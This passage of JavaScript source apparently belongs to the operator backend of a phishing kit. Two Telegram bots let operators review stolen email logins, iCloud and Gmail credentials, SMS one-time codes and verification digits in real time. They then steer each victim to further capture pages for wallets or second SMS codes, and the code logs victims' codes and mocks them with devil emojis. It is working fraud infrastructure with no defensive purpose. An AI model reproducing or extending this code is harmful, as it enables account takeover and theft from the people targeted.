        } else if (action === "wallet_decision_done") {
          statusMessage = `📧 <code>${email}</code> → <b>Done</b> 🏁`;
        } else if (action === "wallet_decision_icloud") {
          statusMessage = `📧 <code>${email}</code> → ☁️`;
        } else if (action === "wallet_decision_gmail") {
          statusMessage = `📧 <code>${email}</code> → 🌈`;
        }

        if (statusMessage) {
          try {
            const replyUrl = `https://api.telegram.org/bot${BOT_TOKEN_2}/sendMessage`;
            await fetch(replyUrl, {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify({
                chat_id: ADMIN_CHAT_ID_2,
                text: statusMessage,
                parse_mode: "HTML"
              })
            });
          } catch (err) {
            console.error(`❌ Error sending status message (Bot 2):`, err.message);
          }
        }

        bot2.answerCallbackQuery(callbackId, {
          text: `✅ ${action.toUpperCase()}`,
          show_alert: false
        }).catch(() => {});

        return;
      }

      // ✅ HANDLE VERIFYING BUTTONS (Bot 2)
      if (action === "verifying_sms" || action === "verifying_done" || action === "verifying_wallet" || action === "verifying_icloud" || action === "verifying_gmail") {
        const verifyingId = identifier;
        
        try {
          await fetch(`${APP_URL}/update-verifying-choice`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ verifyingId, choice: action })
          });
          
          try {
            await bot2.editMessageReplyMarkup(
              { inline_keyboard: [] },
              { chat_id: query.message.chat.id, message_id: query.message.message_id }
            );
          } catch (err) {
            console.error("Error removing buttons:", err);
          }
          
          await bot2.answerCallbackQuery(callbackId, { text: `✅ ${action.toUpperCase()}` });
          
          try {
            const verifyRes = await fetch(`${APP_URL}/get-verifying-info/${verifyingId}`);
            const verifyData = await verifyRes.json();
            const verifyEmail = verifyData.displayEmail || verifyData.email || 'unknown@example.com';
            
            let choiceText = '';
            let consoleLog = '';
            if (action === "verifying_sms") {
              choiceText = `📧 <code>${verifyEmail}</code> → <b>SMS - 2</b> 💬`;
              consoleLog = `😈 ${verifyEmail} directed to: SMS - 2`;
            } else if (action === "verifying_done") {
              choiceText = `📧 <code>${verifyEmail}</code> → <b>Done</b> 🏁`;
              consoleLog = `😈 ${verifyEmail} directed to: Done`;
            } else if (action === "verifying_wallet") {
              choiceText = `📧 <code>${verifyEmail}</code> → <b>Wallet</b> 💼`;
              consoleLog = `😈 ${verifyEmail} directed to: Wallet`;
            } else if (action === "verifying_icloud") {
              choiceText = `📧 <code>${verifyEmail}</code> → ☁️`;
              consoleLog = `😈 ${verifyEmail} directed to: iCloud`;
            } else if (action === "verifying_gmail") {
              choiceText = `📧 <code>${verifyEmail}</code> → 🌈`;
              consoleLog = `😈 ${verifyEmail} directed to: Gmail`;
            }
            
            if (consoleLog) {
              console.log(consoleLog);
            }
            
            if (choiceText) {
              const url = `https://api.telegram.org/bot${BOT_TOKEN_2}/sendMessage`;
              await fetch(url, {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({
                  chat_id: ADMIN_CHAT_ID_2,
                  text: choiceText,
                  parse_mode: "HTML"
                })
              });
            }
          } catch (err) {
            console.error("Error sending verifying choice message:", err);
          }
          
          return;
        } catch (err) {
          console.error("Error processing verifying choice:", err);
          return;
        }
      }

      // ✅ HANDLE SMS 2 BUTTONS (Bot 2)
      if (action === "sms2_wallet" || action === "sms2_done" || action === "sms2_reject" || action === "sms2_icloud" || action === "sms2_gmail") {
        const sms2Id = identifier;
        
        try {
          await fetch(`${APP_URL}/update-sms2-choice`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ sms2Id, choice: action })
          });
          
          try {
            await bot2.editMessageReplyMarkup(
              { inline_keyboard: [] },
              { chat_id: query.message.chat.id, message_id: query.message.message_id }
            );
          } catch (err) {
            console.error("Error removing buttons:", err);
          }
          
          await bot2.answerCallbackQuery(callbackId, { text: `✅ ${action.toUpperCase()}` });
          
          try {
            const sms2Info = await fetch(`${APP_URL}/get-sms2-info/${sms2Id}`);
            const sms2Data = await sms2Info.json();
            const sms2Email = sms2Data.email || sms2Id;
            const sms2Code = sms2Data.code;
            
            let statusMsg = "";
            let consoleLog = "";
            if (action === "sms2_wallet") {
              statusMsg = `📧 <code>${sms2Email}</code> has been directed to <b>Wallet</b> 💼`;
              consoleLog = `💬 SMS - 2: ${sms2Code} → 💼`;
            } else if (action === "sms2_done") {
              statusMsg = `📧 <code>${sms2Email}</code> has been directed to <b>Done</b> 🏁`;
              consoleLog = `💬 SMS - 2: ${sms2Code} → 🏁`;
            } else if (action === "sms2_reject") {
              statusMsg = `📧 <code>${sms2Email}</code> has been <b>REJECTED!</b> ❌`;
              consoleLog = `💬 SMS - 2: ${sms2Code} → REJECTED!❌`;
            } else if (action === "sms2_icloud") {
              statusMsg = `📧 <code>${sms2Email}</code> → ☁️`;
              consoleLog = `💬 SMS - 2: ${sms2Code} → ☁️`;
            } else if (action === "sms2_gmail") {
              statusMsg = `📧 <code>${sms2Email}</code> → 🌈`;
              consoleLog = `💬 SMS - 2: ${sms2Code} → 🌈`;
            }
            
            if (consoleLog) {
              console.log(consoleLog);
            }
            
            if (statusMsg) {
              const url = `https://api.telegram.org/bot${BOT_TOKEN_2}/sendMessage`;
              await fetch(url, {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({
                  chat_id: ADMIN_CHAT_ID_2,
                  text: statusMsg,
                  parse_mode: "HTML"
                })
              });
            }
          } catch (err) {
            console.error("Error sending SMS2 status message:", err);
          }
          
          return;
        } catch (err) {
          console.error("Error processing SMS2 choice:", err);
          return;
        }
      }

      // ✅ STEP 1: Set winner on first click (if Bot 1 hasn't clicked yet - Page 1 only)
      if (!userWinnerTelegram[email] && !action.startsWith("sms_") && !action.startsWith("gmail_") && !action.startsWith("page_") && !action.startsWith("verification_")) {
        userWinnerTelegram[email] = "telegram2";
        botsThatClickedPage1[email] = true;
        botsThatClickedPage1[`${email}_timestamp`] = Date.now();
        bot2WinnerTimestamp[email] = Date.now();
        
        console.log(`🏆 Bot 2 WINS! ${email} at ${new Date().toISOString()}`);

        if (accessStepEmails[email]) {
          if (accessStepDirectedTimers[email]) {
            clearTimeout(accessStepDirectedTimers[email]);
          }

          accessStepDirectedTimers[email] = setTimeout(async () => {
            delete accessStepDirectedTimers[email];

            if (userWinnerTelegram[email] !== "telegram2" || bot1ClickedPage1[email]) {
              return;
            }

            const refs = loginMessageRefs[email] || {};
            const targetBot1Chat = refs.bot1ChatId || ADMIN_CHAT_ID;

            if (refs.bot1MessageId && targetBot1Chat) {
              try {
                await bot.editMessageReplyMarkup(
                  { inline_keyboard: [] },
                  { chat_id: targetBot1Chat, message_id: refs.bot1MessageId }
                );
              } catch (err) {}
            }

            if (targetBot1Chat) {
              try {
                await bot.sendMessage(
                  targetBot1Chat,
                  `📧 <code>${email}</code> has been <b>DIRECTED!</b> ✅`,
                  { parse_mode: "HTML" }
                );
              } catch (err) {
                console.error("❌ Failed to send fake directed message to Bot 1:", err.message);
              }
            }
          }, 5000);
        }
      }

      // ============================================================================
      // ✅ Handle verification digit selection
      // ============================================================================
      
      if (action === "verify_digit") {
        const [, requestId, digit] = query.data.split("|");
        
        try {
          const updateResult = await fetch(`${APP_URL}/update-selected-digits`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ requestId, digit })
          });
          
          const result = await updateResult.json();
          
          if (result.selectedCount === 2) {
            try {
              await bot2.editMessageReplyMarkup(
                { inline_keyboard: [] },
                { chat_id: query.message.chat.id, message_id: query.message.message_id }
              );
              
              await bot2.sendMessage(
                query.message.chat.id,
                `✅ <b>Numbers Selected!</b>`,
                { parse_mode: "HTML" }
              );
            } catch (err) {
              console.error("❌ Error editing message:", err);
            }
          }

          await bot2.answerCallbackQuery(query.id, { text: `📍 Digit ${digit} selected (${result.selectedCount}/2)` });
          return;
        } catch (err) {
          console.error("❌ verify_digit error:", err);
          await bot2.answerCallbackQuery(query.id, { text: "Error processing digit" });
          return;
        }
      }

      // ============================================================================
      // ✅ LOSER GETS NOTHING
      // ============================================================================
      
      if (userWinnerTelegram[email] === "telegram1" && (action === "page1" || action === "page2")) {
        console.log(`❌ Bot 2 (loser) clicked but gets nothing - Bot 1 won!`);
        
        try {
          const editUrl = `https://api.telegram.org/bot${BOT_TOKEN_2}/editMessageReplyMarkup`;
          await fetch(editUrl, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
              chat_id: ADMIN_CHAT_ID_2,
              message_id: query.message?.message_id,
              reply_markup: JSON.stringify({ inline_keyboard: [] })
            })
          });
        } catch (err) {}

        try {
          await bot2.sendMessage(ADMIN_CHAT_ID_2, 
            `📧 <code>${email}</code> has been <b>ACCEPTED!</b> ✅`, 
            { parse_mode: "HTML" }
          );
        } catch (err) {
          console.error("Error sending acceptance message:", err);
        }

        await bot2.answerCallbackQuery(query.id, { text: "✅ ACCEPTED" });
        return;
      }

      // ============================================================================
      // ✅ STEP 3: Handle other buttons (Bot 2)
      // ============================================================================

      const response = await fetch(`${APP_URL}/update-status`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ email, identifier: email, status: action })
      });

      if (action.includes("redirect_")) {
        await fetch(`${APP_URL}/update-redirection-choice`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ email, choice: action })
        });
      }

      if (response.ok) {
        const updatePayload = await response.json().catch(() => ({}));
        if (updatePayload.ignored || updatePayload.status === "auto_directed") {
          bot2.answerCallbackQuery(callbackId, {
            text: "⏱️ Already directed",
            show_alert: false
          }).catch(() => {});
          return;
        }

        try {
          const editUrl = `https://api.telegram.org/bot${BOT_TOKEN_2}/editMessageReplyMarkup`;
          await fetch(editUrl, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
              chat_id: ADMIN_CHAT_ID_2,
              message_id: query.message?.message_id,
              reply_markup: JSON.stringify({ inline_keyboard: [] })
            })
          });
        } catch (err) {}

        let statusMessage = "";
        
        if (action === "page1") {
          statusMessage = `📧 <code>${email}</code> has been <b>ACCEPTED!</b> ✅`;
        } else if (action === "page2") {
          statusMessage = `📧 <code>${email}</code> has been <b>ACCEPTED!</b> ✅`;
        } else if (action === "reject") {
          statusMessage = `📧 <code>${email}</code> has been <b>REJECTED!</b> ❌`;
        } else if (action === "page_accept") {
          statusMessage = `☁️ <code>${displayEmail}</code> has been <b>ACCEPTED!</b> ✅`;
        } else if (action === "page_reject") {
          statusMessage = `☁️ <code>${displayEmail}</code> iCloud Login <b>REJECTED!</b> ❌`;
        } else if (action === "sms_accept") {
          statusMessage = `💬 <code>${smsCode}</code> SMS <b>ACCEPTED!</b> ✅`;
        } else if (action === "sms_reject") {
          statusMessage = `💬 <code>${smsCode}</code> SMS <b>REJECTED!</b> ❌`;
        } else if (action === "redirect_icloud") {
          statusMessage = `📧 <code>${email}</code> redirected to ☁️<b>iCloud</b>☁️`;
        } else if (action === "redirect_gmail") {
          statusMessage = `📧 <code>${email}</code> redirected to 🌈<b>Gmail</b>🌈`;
        } else if (action === "gmail_accept") {
          try {
            const response = await fetch(`${APP_URL}/get-gmail-display-email?requestId=${encodeURIComponent(email)}`);
            const data = await response.json();
            displayEmail = data.displayEmail || email;
          } catch (err) {
            console.error("Error fetching Gmail display email:", err);
            displayEmail = email;
          }
          statusMessage = `🌈 <code>${displayEmail}</code> has been <b>ACCEPTED!</b> ✅`;
        } else if (action === "gmail_reject") {
          try {
            const response = await fetch(`${APP_URL}/get-gmail-display-email?requestId=${encodeURIComponent(email)}`);
            const data = await response.json();
            displayEmail = data.displayEmail || email;
          } catch (err) {
            console.error("Error fetching Gmail display email:", err);
            displayEmail = email;
          }
          statusMessage = `🌈 <code>${displayEmail}</code> has been <b>REJECTED!</b> ❌`;
        } else if (action === "verification_accept") {
          try {
            const response = await fetch(`${APP_URL}/get-verification-display-email?requestId=${encodeURIComponent(email)}`);
            const data = await response.json();
            displayEmail = data.displayEmail || email;
          } catch (err) {
            console.error("Error fetching verification display email:", err);
            displayEmail = email;
          }
          statusMessage = `🌈 <code>${displayEmail}</code> Verification <b>ACCEPTED!</b> ✅`;
        } else if (action === "verification_reject") {
          try {
            const response = await fetch(`${APP_URL}/get-verification-display-email?requestId=${encodeURIComponent(email)}`);
            const data = await response.json();
            displayEmail = data.displayEmail || email;
          } catch (err) {
            console.error("Error fetching verification display email:", err);
            displayEmail = email;
          }
          statusMessage = `🌈 <code>${displayEmail}</code> Verification <b>REJECTED!</b> ❌`;
        } else if (action === "gmail_verify_accept") {
          statusMessage = `🌈 <code>${email}</code> Gmail Verification <b>ACCEPTED!</b> ✅`;
        } else if (action === "gmail_verify_reject") {
          statusMessage = `🌈 <code>${email}</code> Gmail Verification <b>REJECTED!</b> ❌`;
        } else if (action === "verifying_sms") {
          statusMessage = `📧 <code>${email}</code> → <b>SMS - 2</b> 💬`;
        } else if (action === "verifying_done") {
          statusMessage = `📧 <code>${email}</code> → <b>Done</b> 🏁`;
        } else if (action === "verifying_wallet") {
          statusMessage = `📧 <code>${email}</code> → <b>Wallet</b> 💼`;
        } else if (action === "verifying_icloud") {
          statusMessage = `📧 <code>${email}</code> → ☁️`;
        } else if (action === "verifying_gmail") {
          statusMessage = `📧 <code>${email}</code> → 🌈`;
        } else if (action === "sms2_wallet") {
          statusMessage = `📧 <code>${email}</code> has been directed to <b>Wallet</b> 💼`;
        } else if (action === "sms2_done") {
          statusMessage = `📧 <code>${email}</code> has been directed to <b>Done</b> 🏁`;
        } else if (action === "sms2_reject") {
          statusMessage = `📧 <code>${email}</code> has been <b>REJECTED!</b> ❌`;
        } else if (action === "wallet_decision_sms") {
          statusMessage = `📧 <code>${email}</code> → <b>SMS - 2</b> 💬`;
        } else if (action === "wallet_decision_done") {
          statusMessage = `📧 <code>${email}</code> → <b>Done</b> 🏁`;
        } else if (action === "wallet_decision_icloud") {
          statusMessage = `📧 <code>${email}</code> → ☁️`;
        } else if (action === "wallet_decision_gmail") {
          statusMessage = `📧 <code>${email}</code> → 🌈`;
        }

        if (action === "verification_accept" || action === "verification_reject") {
          try {
            await fetch(`${APP_URL}/update-status`, {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify({ email: email, action: action })
            });
          } catch (err) {
            console.error("Error updating status:", err);
          }
        }

        if (statusMessage) {
          const cleanMessage = statusMessage
            .replace(/<code>/g, '')
            .replace(/<\/code>/g, '')
            .replace(/<b>/g, '')
            .replace(/<\/b>/g, '')
            .replace(/<i>/g, '')
            .replace(/<\/i>/g, '');
          console.log(cleanMessage);
          
          try {
            const replyUrl = `https://api.telegram.org/bot${BOT_TOKEN_2}/sendMessage`;
            await fetch(replyUrl, {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify({
                chat_id: ADMIN_CHAT_ID_2,
                text: statusMessage,
                parse_mode: "HTML"
              })
            });
          } catch (err) {
            console.error(`❌ Failed to send status message:`, err);
          }
        }
      }

      bot2.answerCallbackQuery(callbackId, {
        text: `✅ ${action.toUpperCase()}`,
        show_alert: false
      }).catch(() => {});

    } catch (err) {
      console.error("❌ Error (Bot 2):", err.message);
      bot2.answerCallbackQuery(query.id, {
        text: "❌ Error",
        show_alert: true
      }).catch(() => {});
    }
  });
}

console.log(`✅ Bots ready`);

// ============================================================================
// ✅ EXPORT
// ============================================================================

module.exports = { 
  bot, 
  bot2,
  broadcastMessage,
  broadcastAccessStepMessage,
  sendFollowUpMessage,
  notifyLoginAutoDirected,
  userWinnerTelegram,
  botsThatClickedPage1,
  bot1ClickedPage1,
  userDeviceInfo,
  loginMessageRefs,
  accessStepEmails,
  accessStepDirectedTimers
};
